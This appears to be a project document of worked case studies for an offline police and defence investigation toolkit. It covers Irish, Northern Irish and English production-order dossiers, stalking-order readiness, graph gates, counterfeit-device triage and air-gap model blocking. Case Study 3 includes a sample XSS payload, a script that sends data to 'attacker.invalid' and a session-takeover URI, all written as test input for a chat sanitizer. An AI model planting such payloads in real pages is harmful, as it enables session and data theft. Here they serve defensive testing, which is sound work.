# Modularity & Tri-Jurisdiction Intranet Case Studies (`IE` · `NI` · `EN`/`WL` · Shared)

> **Operational Scope:** Four concrete, end-to-end worked case studies demonstrating how Cianchosaint's bounded `sruth/cianchosaint/` modules operate strictly offline across British Isles policing, defence, and cyber-oversight agencies under **`BUSL-1.1 v2` (British-Isles-only)**. Zero external cloud egress is permitted for `INTERNAL` or `RESTRICTED` clearance tiers, and every statutory dossier enforces `auto_submitted=False` and `human_review_required=True`.
>
> **Companion Docs:** [Secure Intranet Playbook](../SECURE-INTRANET-CLONE-AND-TANGENTS-PLAYBOOK.md) · [Architecture Diagrams & Pipelines](../ARCHITECTURE-DIAGRAMS-AND-PIPELINES.md) · [UK / ROI / NI / England Contrast & Converge](../UK-ROI-NI-ENGLAND-CYBER-GEMINI-CONTRAST-CONVERGE.md)

All Python snippets below import real Cianchosaint symbols and execute cleanly from the monorepo root (`PYTHONPATH=.`).

---

## Case Study 1 — Republic of Ireland (`IE`): An Garda Síochána (`GNCCB` / `SDU`)

**Scenario:** An Garda Síochána's Garda National Cyber Crime Bureau (`GNCCB`) and Special Detective Unit (`SDU`) investigate an emergency stalking and cyber-extortion campaign directed at a Dublin-based public sector employee via a **Meta** account whose immutable numeric UID has been captured. Because *Ireland* is an EU Member State, legal process routes through **EU e-Evidence Regulation `(EU) 2023/1543`** (8-hour emergency European Production Order, `EPO`) rather than the UK-US Data Access Agreement (`COPO 2019`), must satisfy Irish Supreme Court ***Dwyer* / *Quirke*** specificity, and must carry a mandatory **Non-Disclosure Order (`NDO` / gag order)** to stop automated platform user notice. Independent oversight resolves locally to **Fiosrú** (Office of the Police Ombudsman, ROI).

**Modules Used:**
- [`platform_production_and_spo.py`](../../meaisinfhoghlaim/investigator_workbench/platform_production_and_spo.py) — `draft_lawful_platform_production_dossier`
- [`british_isles_oversight_and_devolved_sources.py`](../../dlt_sources/cianchosaint/oversight_and_devolved/british_isles_oversight_and_devolved_sources.py) — `STATUTORY_OVERSIGHT_BODIES`, `UK_ROI_ASYMMETRIC_SEAMS`

```python
from sruth.cianchosaint.dlt_sources.cianchosaint.oversight_and_devolved.british_isles_oversight_and_devolved_sources import (
    STATUTORY_OVERSIGHT_BODIES,
    UK_ROI_ASYMMETRIC_SEAMS,
)
from sruth.cianchosaint.meaisinfhoghlaim.investigator_workbench.platform_production_and_spo import (
    draft_lawful_platform_production_dossier,
)

# 1. Draft an emergency EU e-Evidence EPO dossier targeting Meta Platforms Ireland Ltd.
dossier_ie = draft_lawful_platform_production_dossier(
    case_ref="AGS-GNCCB-2026-0412",
    jurisdiction="IE",
    platform="meta",
    target_uid="100084920194821",
    offence_category="stalking",
    max_custodial_months=60,
    emergency=True,
    corroborated_serial_or_group_risk=True,
    facts_summary=(
        "Repeated targeted stalking messages and extortion threats logged on "
        "2026-12-20 and 2026-12-21 against Dublin complainant; corroborated risk."
    ),
    observed_handle="@dublin_shadow_example",
)

# 2. Verify EU e-Evidence 8h deadline, non-COPO routing, and mandatory NDO gag order
assert dossier_ie["jurisdiction"] == "IE"
assert dossier_ie["copo_2019_eligible"] is False
assert dossier_ie["target_controller"] == "Meta Platforms Ireland Ltd. (Dublin, IE)"
assert dossier_ie["compliance_deadline"] == "8 hours (emergency EPO)"
assert dossier_ie["non_disclosure_order_required"] is True
assert dossier_ie["proportionality_passed"] is True
assert dossier_ie["content_production_allowed"] is True
assert dossier_ie["auto_submitted"] is False
assert dossier_ie["human_review_required"] is True
assert any("Dwyer / Quirke" in s for s in dossier_ie["statutory_instruments"])

# 3. Look up Fiosrú statutory oversight & the UK-ROI platform-regulation seam offline
fiosru = next(b for b in STATUTORY_OVERSIGHT_BODIES if b["source_id"] == "fiosru_garda_ombudsman")
platform_seam = next(s for s in UK_ROI_ASYMMETRIC_SEAMS if s["seam_id"] == "online_platform_regulation")

print("IE EPO:", dossier_ie["compliance_deadline"], "| NDO:", dossier_ie["non_disclosure_order_required"])
print("Controller:", dossier_ie["target_controller"])
print("Oversight:", fiosru["body_name"], "->", fiosru["official_url"])
print("Cross-border seam:", platform_seam["roi_bodies"], "vs", platform_seam["uk_ni_bodies"])
```

**Operational Takeaways:**
- Providing `facts_summary` satisfies the explicit ***Dwyer*/*Quirke*** factual-nexus check; omitting it triggers a dossier warning.
- Immutable numeric UID validation guards against *deletion-illusion loss* if the suspect rotates `@dublin_shadow_example`.
- `copo_2019_eligible` stays `False` for `IE` — preventing invalid UK-US DAA orders from being served out of Dublin.

---

## Case Study 2 — Northern Ireland (`NI`): PSNI `CDIT` / Palace Barracks Liaison

**Scenario:** PSNI's Centralised Digital Intelligence Team (`CDIT`) handles a repeat multi-locus stalking pattern transitioning from `Location_A` (Belfast city centre) to `Location_B` (South Antrim residential street). The case involves **Protection from Stalking Act (NI) 2022** `F.O.U.R.` scoring (`Fixated`, `Obsessive`, `Unwanted`, `Repeated`), a **s.14 3-day alias-notification checklist** once the suspect is identified, a hard **Gaffer Sub-Judice Firewall** block preventing accidental linking of a `criminal_complainant` node to a `political_party` node, a durable **SQLite WAL 5x5x5 NIM** shift handover across 12-hour policing shifts, and **PONI** oversight metadata.

**Modules Used:**
- [`platform_production_and_spo.py`](../../meaisinfhoghlaim/investigator_workbench/platform_production_and_spo.py) — `build_multi_locus_spo_dossier`
- [`bailo_gaffer_intranet_gates.py`](../../meaisinfhoghlaim/intranet_governance/bailo_gaffer_intranet_gates.py) — `GafferBuslAndSubJudiceGate`
- [`shift_handover_and_nim.py`](../../meaisinfhoghlaim/intranet_governance/shift_handover_and_nim.py) — `DurableIntranetCaseStore`
- [`british_isles_oversight_and_devolved_sources.py`](../../dlt_sources/cianchosaint/oversight_and_devolved/british_isles_oversight_and_devolved_sources.py) — `STATUTORY_OVERSIGHT_BODIES`

```python
from sruth.cianchosaint.dlt_sources.cianchosaint.oversight_and_devolved.british_isles_oversight_and_devolved_sources import (
    STATUTORY_OVERSIGHT_BODIES,
)
from sruth.cianchosaint.meaisinfhoghlaim.intranet_governance.bailo_gaffer_intranet_gates import (
    GafferBuslAndSubJudiceGate,
)
from sruth.cianchosaint.meaisinfhoghlaim.intranet_governance.shift_handover_and_nim import (
    DurableIntranetCaseStore,
)
from sruth.cianchosaint.meaisinfhoghlaim.investigator_workbench.platform_production_and_spo import (
    build_multi_locus_spo_dossier,
)

# 1. Build multi-locus F.O.U.R. SPO readiness dossier (Location_A -> Location_B)
spo_ni = build_multi_locus_spo_dossier(
    case_ref="PSNI-CDIT-2026-0881",
    jurisdiction="NI",
    incidents=[
        {"location_id": "Location_A", "channel": "following", "unwanted": True},
        {"location_id": "Location_B", "channel": "watching", "unwanted": True},
    ],
    victim_vulnerability_known_to_suspect=True,
    hostility_aggravators=["disability"],
    suspect_identified=True,
)
assert spo_ni["multi_locus_transition"] is True
assert spo_ni["four_score"] == 4
assert spo_ni["spo_application_ready"] is True
assert any("3 days" in item for item in spo_ni["alias_notification_checklist"])

# 2. Sub-Judice Firewall blocks criminal_complainant <-> political_party edge under RESTRICTED
gate = GafferBuslAndSubJudiceGate()
blocked_edge = gate.validate_edge(
    source_type="criminal_complainant",
    target_type="political_party",
    jurisdiction="NI",
    clearance_scope="RESTRICTED",
    provenance_sources=["PSNI-CDIT-2026-0881"],
)
assert blocked_edge["allowed"] is False
assert blocked_edge["sub_judice_firewall_triggered"] is True

# 3. Persist 5x5x5 NIM shift handover + offline Stroom audit event (use file path on disk in prod)
store = DurableIntranetCaseStore(":memory:")
nim_rec = store.record_nim_entry(
    case_ref="PSNI-CDIT-2026-0881",
    agency="psni",
    jurisdiction="NI",
    source_reliability="B",
    info_intelligence="2",
    handling_code="3",
    summary="Multi-locus Location_A -> Location_B transition; SPO s.14 alias checklist drafted.",
    assigned_shift="NIGHT-2026-12-28",
    clearance_scope="RESTRICTED",
    handover_notes="Pending supervisory sign-off before Magistrates' Court application.",
)
store.ingest_stroom_event(
    source_id="psni_cdit_gate",
    event_type="sub_judice_edge_blocked",
    severity="WARN",
    jurisdiction="NI",
    message=blocked_edge["reason"],
    payload={"case_ref": "PSNI-CDIT-2026-0881", "nim_grade": nim_rec["nim_grade"]},
)

handover = store.list_shift_handover(assigned_shift="NIGHT-2026-12-28")
poni = next(b for b in STATUTORY_OVERSIGHT_BODIES if b["source_id"] == "poni_ni")

print("SPO ready:", spo_ni["spo_application_ready"], "| F.O.U.R.:", spo_ni["four_score"])
print("Sub-Judice blocked:", blocked_edge["sub_judice_firewall_triggered"])
print("Shift handover count:", len(handover), "| NIM grade:", handover[0]["nim_grade"])
print("Oversight:", poni["body_name"], "->", poni["official_url"])
```

**Operational Takeaways:**
- In production intranet deployments, pass a persistent file path (e.g., `stedding/chosaint_vault/intranet_cases.sqlite3`) to `DurableIntranetCaseStore(...)` so WAL-backed records survive process restarts across 12-hour shifts.
- Even when provenance is attached, `GafferBuslAndSubJudiceGate` deterministically refuses any `INTERNAL`/`RESTRICTED` edge bridging criminal casework/complainants and political actors.

---

## Case Study 3 — England & Wales (`EN`/`WL`): Met Police / UK Forces

**Scenario:** A Metropolitan Police (`MET`) cyber-enabled harassment unit receives a Stage-1 structural graph of a coordinated online group plus a seized HTML chat export containing active `<script>` tags, an inline `onload=` handler, and a suspicious `tg://login` / `CVE-2026-107181` session-takeover URI. To comply with **Article 8 ECHR** and **NPCC Levels 1–5 OSINT** proportionality, the unit must (a) stratify the group into inner-ring organisers vs excluded passive bystanders, (b) sanitize the chat export strictly offline while retaining the SHA-256 chain of custody, (c) verify **`COPO 2019`** (`>= 12` months custodial gate) eligibility for US-based **Discord** production orders, and (d) record **IOPC** / **NPCC** governance references.

**Modules Used:**
- [`platform_production_and_spo.py`](../../meaisinfhoghlaim/investigator_workbench/platform_production_and_spo.py) — `stratify_group_topology_rings`, `draft_lawful_platform_production_dossier`
- [`chat_and_device_sanitizer.py`](../../meaisinfhoghlaim/investigator_workbench/chat_and_device_sanitizer.py) — `sanitize_suspect_chat_export`
- [`british_isles_oversight_and_devolved_sources.py`](../../dlt_sources/cianchosaint/oversight_and_devolved/british_isles_oversight_and_devolved_sources.py) — `STATUTORY_OVERSIGHT_BODIES`

```python
from sruth.cianchosaint.dlt_sources.cianchosaint.oversight_and_devolved.british_isles_oversight_and_devolved_sources import (
    STATUTORY_OVERSIGHT_BODIES,
)
from sruth.cianchosaint.meaisinfhoghlaim.investigator_workbench.chat_and_device_sanitizer import (
    sanitize_suspect_chat_export,
)
from sruth.cianchosaint.meaisinfhoghlaim.investigator_workbench.platform_production_and_spo import (
    draft_lawful_platform_production_dossier,
    stratify_group_topology_rings,
)

# 1. Two-Stage Group-Topology stratification excludes passive outer-ring bystanders
members = [
    {"uid": "101", "role": "admin", "cross_group_count": 2},
    {"uid": "102", "role": "bot_operator", "cross_group_count": 1},
    {"uid": "201", "role": "member", "cross_group_count": 0},
    {"uid": "202", "role": "member", "cross_group_count": 0},
]
edges = [
    {"source_uid": "101", "target_uid": "102"},
    {"source_uid": "101", "target_uid": "201"},
]
topology = stratify_group_topology_rings(members, edges, min_inner_ring_score=2.5)
inner_uids = [m["uid"] for m in topology["inner_ring_targets"]]
excluded_uids = [m["uid"] for m in topology["outer_ring_excluded"]]
assert inner_uids == ["101", "102"]
assert sorted(excluded_uids) == ["201", "202"]

# 2. Defang seized suspect HTML chat export (XSS + CVE-2026-107181 tg:// session URI)
raw_export = (
    '<div onload="evil()">Hi</div>'
    "<script>fetch('https://attacker.invalid/steal')</script>"
    '<a href="tg://login?token=abc">CVE-2026-107181</a>'
)
sanitized = sanitize_suspect_chat_export(raw_export, filename="seized_discord_tg_dump.html")
assert sanitized["risk_level"] == "HIGH"
assert sanitized["safe_for_direct_browser_open"] is False
assert "stripped_active_html_tag_block" in sanitized["findings"]
assert "flagged_suspicious_telegram_or_session_uri_cve_2026_107181" in sanitized["findings"]

# 3. Verify COPO 2019 eligibility for inner-ring organiser on Discord (19-digit snowflake UID)
dossier_en = draft_lawful_platform_production_dossier(
    case_ref="MET-CYBER-2026-1190",
    jurisdiction="EN",
    platform="discord",
    target_uid="1192837465019283746",
    offence_category="cyber_extortion",
    max_custodial_months=84,
    corroborated_serial_or_group_risk=True,
    facts_summary="Inner-ring admin coordinating extortion campaign; Stage-2 targeted request.",
)
assert dossier_en["copo_2019_eligible"] is True
assert dossier_en["target_controller"] == "Discord Inc. (San Francisco, US)"
assert dossier_en["non_disclosure_order_required"] is True

# 4. Pull IOPC & NPCC Levels 1-5 OSINT oversight references
iopc = next(b for b in STATUTORY_OVERSIGHT_BODIES if b["source_id"] == "iopc_ew")
npcc = next(b for b in STATUTORY_OVERSIGHT_BODIES if b["source_id"] == "npcc_osint_guidance")

print("Inner ring:", inner_uids, "| Excluded bystanders:", excluded_uids)
print("Sanitizer risk:", sanitized["risk_level"], "| Original SHA:", sanitized["original_sha256"][:12])
print("COPO 2019 eligible:", dossier_en["copo_2019_eligible"], "| Controller:", dossier_en["target_controller"])
print("Oversight:", iopc["source_id"], "&", npcc["source_id"])
```

**Operational Takeaways:**
- Passive outer-ring members (`201`, `202`) are explicitly dropped from Stage-2 targeted warrant scope under `art8_proportionality_filter_applied=True`.
- `sanitize_suspect_chat_export` always returns `safe_for_direct_browser_open=False` while preserving `original_sha256` alongside `sanitized_sha256`.

---

## Case Study 4 — Converged Tri-Jurisdiction Cyber & Hardware (`HMGCC` · `MDP` · `IDF` · `NICSC`)

**Scenario:** A joint air-gapped enclave supporting **HMGCC**, **Ministry of Defence Police (`MDP`)**, **Irish Defence Forces (`IDF` / `J2`)**, and **NICSC** verifies its zero-egress intranet clone using `intranet_airgap_bootstrap.py` (`verify-airgap`, `validate-overlay`, `scaffold-tangent`), runs offline custody triage on a suspect **claimed-Apple** handset seized at a strategic site (showing MediaTek silicon, missing Secure Enclave attestation, ERM haptic motor, dummy camera lens, and `BADBOX 2.0` firmware IOC), and confirms that **`BailoApprovalWorkflow`** deterministically blocks Zone-A cloud Gemini models when `INTRANET_AIRGAP_MODE=1` while allowing local `unsloth_studio/gemma-4-26b-a4b-it-gguf`.

**Modules & CLI Used:**
- [`intranet_airgap_bootstrap.py`](../../scripts/intranet_airgap_bootstrap.py) — `verify-airgap`, `validate-overlay`, `scaffold-tangent`
- [`chat_and_device_sanitizer.py`](../../meaisinfhoghlaim/investigator_workbench/chat_and_device_sanitizer.py) — `triage_counterfeit_or_implanted_device`
- [`bailo_gaffer_intranet_gates.py`](../../meaisinfhoghlaim/intranet_governance/bailo_gaffer_intranet_gates.py) — `BailoApprovalWorkflow`

### Step A — CLI Air-Gap Bootstrap, Overlay Validation & Tangent Scaffolding

```bash
# 1. Confirm zero-egress air-gap posture (no MOTHERDUCK_TOKEN, cloud models blocked in Bailo v2)
INTRANET_AIRGAP_MODE=1 python3 sruth/cianchosaint/scripts/intranet_airgap_bootstrap.py \
  verify-airgap

# 2. Validate a private agency intranet overlay (never merged into public osint_allowlist.yaml)
python3 sruth/cianchosaint/scripts/intranet_airgap_bootstrap.py \
  validate-overlay --overlay ./intranet_sources_overlay.yaml

# 3. Scaffold a self-directed agency tangent kit (OpenSpec + Pydantic v2 + HF Transformers + DLT + Tool + Test)
python3 sruth/cianchosaint/scripts/intranet_airgap_bootstrap.py \
  scaffold-tangent \
  --agency mdp \
  --tangent-name perimeter_device_triage \
  --jurisdiction BI_SHARED \
  --clearance RESTRICTED \
  --output-dir ./tangents/mdp_perimeter_device_triage
```

### Step B — Offline Counterfeit/Implanted Device Triage & Bailo v2 Air-Gap Gate

```python
from sruth.cianchosaint.meaisinfhoghlaim.intranet_governance.bailo_gaffer_intranet_gates import (
    BailoApprovalWorkflow,
)
from sruth.cianchosaint.meaisinfhoghlaim.investigator_workbench.chat_and_device_sanitizer import (
    triage_counterfeit_or_implanted_device,
)

# 1. Offline hardware triage flags Huaqiangbei clone + BADBOX 2.0 firmware risk
hw_result = triage_counterfeit_or_implanted_device(
    {
        "claimed_brand": "apple",
        "soc_vendor": "mediatek",
        "secure_enclave_attested": False,
        "haptic_actuator": "erm",
        "spatial_audio_latency_ms": 145.0,
        "unexpected_play_store_on_ios_skin": True,
        "dummy_camera_lenses": 1,
        "badbox_2_firmware_ioc": True,
        "uv_packaging_qr_verified": False,
    }
)
assert hw_result["verdict"] == "LIKELY_COUNTERFEIT_OR_COMPROMISED"
assert hw_result["offline_local_triage"] is True
assert hw_result["human_review_required"] is True

# 2. BailoApprovalWorkflow blocks cloud Gemini models in air-gap mode and permits local Gemma 4
bailo = BailoApprovalWorkflow()
cloud_check = bailo.check_model_allowed(
    "google_ai_ultra/gemini-4-carbon-aistudio",
    clearance_scope="PUBLIC",
    airgap_mode=True,
)
local_check = bailo.check_model_allowed(
    "unsloth_studio/gemma-4-26b-a4b-it-gguf",
    clearance_scope="RESTRICTED",
    airgap_mode=True,
)
assert cloud_check["allowed"] is False
assert local_check["allowed"] is True
assert local_check["egress"] == "local_only"

print("Hardware verdict:", hw_result["verdict"], "| Indicators:", hw_result["indicator_count"])
print("Action:", hw_result["recommended_action"])
print("Cloud allowed in air-gap:", cloud_check["allowed"], "| Local Gemma 4 allowed:", local_check["allowed"])
```

**Operational Takeaways:**
- `verify-airgap` checks `INTRANET_AIRGAP_MODE=1`, unset `MOTHERDUCK_TOKEN`, local Gemma 4 availability, and cloud-model blocking inside `BailoApprovalWorkflow` — with zero outbound network calls.
- `validate-overlay` enforces `licence_posture: BUSL-1.1-v2-british-isles`, `external_egress_allowed: false`, valid British Isles jurisdictions, and `dpia_ref` presence on every private internal endpoint.
- Any suspect hardware flagged `LIKELY_COUNTERFEIT_OR_COMPROMISED` is routed to Faraday isolation and **HMGCC PHOTON-TOPO** X-ray / lab teardown rather than plugged into trusted docking infrastructure.
